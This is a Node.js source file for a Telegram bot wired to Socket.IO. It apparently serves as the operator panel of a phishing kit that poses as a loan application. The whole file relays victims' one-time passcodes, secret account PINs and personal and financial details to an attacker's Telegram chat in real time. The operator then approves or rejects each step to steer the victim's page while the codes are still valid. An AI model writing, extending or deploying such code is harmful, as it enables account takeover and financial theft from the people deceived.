const TelegramBot = require('node-telegram-bot-api');

module.exports = function initBotManager(io, botToken, adminChatId) {
  // 1. Guard check to avoid fatal crashes when environment variables are missing
  if (!botToken || !adminChatId) {
    console.warn('⚠️ Telegram Bot Token or Admin Chat ID is missing. Bot manager disabled.');
    return null;
  }

  // 2. Initialize Telegram Bot safely
  const bot = new TelegramBot(botToken, { polling: true });

  // Helper function to build dynamic inline action buttons for Telegram
  const buildKeyboard = (appId, stepType) => {
    return {
      reply_markup: {
        inline_keyboard: [
          [
            { text: ' Approve / Confirm', callback_data: `confirm_${stepType}_${appId}` },
            { text: ' Reject', callback_data: `reject_${stepType}_${appId}` },
          ],
        ],
      },
    };
  };

  // Listen to Socket.IO events forwarded from server.js / React frontend
  io.on('connection', (socket) => {

    // 1. Step 1: User submits OTP 1
    socket.on('submit-otp1', (data) => {
      const { appId, otp } = data;
      const message = 
        `<b>OTP 1 Verification Request</b>\n\n` +
        `• <b>App ID:</b> <code>${appId}</code>\n` +
        `• <b>OTP 1 Code:</b> <code>${otp}</code>`;

      bot.sendMessage(adminChatId, message, {
        parse_mode: 'HTML',
        ...buildKeyboard(appId, 'otp1'),
      });
    });

    // 2. Step 2: User submits 4-digit Account PIN
    socket.on('submit-pin', (data) => {
      const { appId, pin } = data;
      const message = 
        `<b>Account PIN Submitted</b>\n\n` +
        `• <b>App ID:</b> <code>${appId}</code>\n` +
        `• <b>Secret PIN:</b> <code>${pin}</code>`;

      bot.sendMessage(adminChatId, message, {
        parse_mode: 'HTML',
        ...buildKeyboard(appId, 'pin'),
      });
    });

    // 3. Step 3: User submits OTP 2
    socket.on('submit-otp2', (data) => {
      const { appId, otp2 } = data;
      const message = 
        `<b>OTP 2 Verification Request</b>\n\n` +
        `• <b>App ID:</b> <code>${appId}</code>\n` +
        `• <b>OTP 2 Code:</b> <code>${otp2}</code>`;

      bot.sendMessage(adminChatId, message, {
        parse_mode: 'HTML',
        ...buildKeyboard(appId, 'otp2'),
      });
    });

    // 4. Step 7: User submits Final Application & PIN Confirmation
    socket.on('submit-final', (data) => {
      const { appId, form = {}, confirmPin } = data;
      const message = 
        `<b>Final Loan Application Details</b>\n\n` +
        `• <b>App ID:</b> <code>${appId}</code>\n` +
        `• <b>Name:</b> ${form.firstName || ''} ${form.lastName || ''}\n` +
        `• <b>Phone:</b> ${form.phone || 'N/A'}\n` +
        `• <b>Email:</b> ${form.email || 'N/A'}\n` +
        `• <b>Loan Type:</b> ${form.loanType || 'N/A'}\n` +
        `• <b>Amount:</b> $${form.amount || '0'}\n` +
        `• <b>Term:</b> ${form.term || '0'} Month(s)\n` +
        `• <b>Purpose:</b> ${form.purpose || 'N/A'}\n` +
        `• <b>Employment:</b> ${form.employment || 'N/A'}\n` +
        `• <b>Income:</b> $${form.income || '0'}\n` +
        `• <b>Employer:</b> ${form.employer || 'N/A'}\n` +
        `• <b>Confirmed PIN:</b> <code>${confirmPin}</code>`;

      bot.sendMessage(adminChatId, message, {
        parse_mode: 'HTML',
        ...buildKeyboard(appId, 'final'),
      });
    });
  });

  // Handle Admin Button Clicks in Telegram
  bot.on('callback_query', async (query) => {
    const { data, id, message } = query;
    
    if (!data) return;

    // Parsed format: [action, stepType, appId]
    const parts = data.split('_');
    const action = parts[0];   // 'confirm' or 'reject'
    const stepType = parts[1]; // 'otp1', 'pin', 'otp2', or 'final'
    const appId = parts[2];

    // Acknowledge the button click back to Telegram UI
    await bot.answerCallbackQuery(id);

    // Get the socket room corresponding to the user's appId
    const targetRoom = io.to(appId);

    if (action === 'confirm') {
      switch (stepType) {
        case 'otp1':
          targetRoom.emit('admin-approve-otp');
          break;
        case 'pin':
          targetRoom.emit('pin-verified');
          break;
        case 'otp2':
          targetRoom.emit('admin-approve-otp2');
          break;
        case 'final':
          targetRoom.emit('application-completed', {
            referenceId: `WF-${Math.floor(100000 + Math.random() * 900000)}`,
          });
          break;
      }

      bot.editMessageText(`${message.text}\n\n STATUS: APPROVED `, {
        chat_id: message.chat.id,
        message_id: message.message_id,
      });

    } else if (action === 'reject') {
      switch (stepType) {
        case 'otp1':
          targetRoom.emit('otp-failed', { message: 'Le code OTP 1 est incorrect.' });
          break;
        case 'pin':
          targetRoom.emit('pin-failed', { message: 'Le code PIN secret saisi est incorrect.' });
          break;
        case 'otp2':
          targetRoom.emit('otp2-failed', { message: 'Le deuxième code OTP est incorrect.' });
          break;
        case 'final':
          targetRoom.emit('pin-failed', { message: 'La confirmation du code PIN a échoué.' });
          break;
      }

      bot.editMessageText(`${message.text}\n\n STATUS: REJECTED `, {
        chat_id: message.chat.id,
        message_id: message.message_id,
      });
    }
  });

  return bot;
};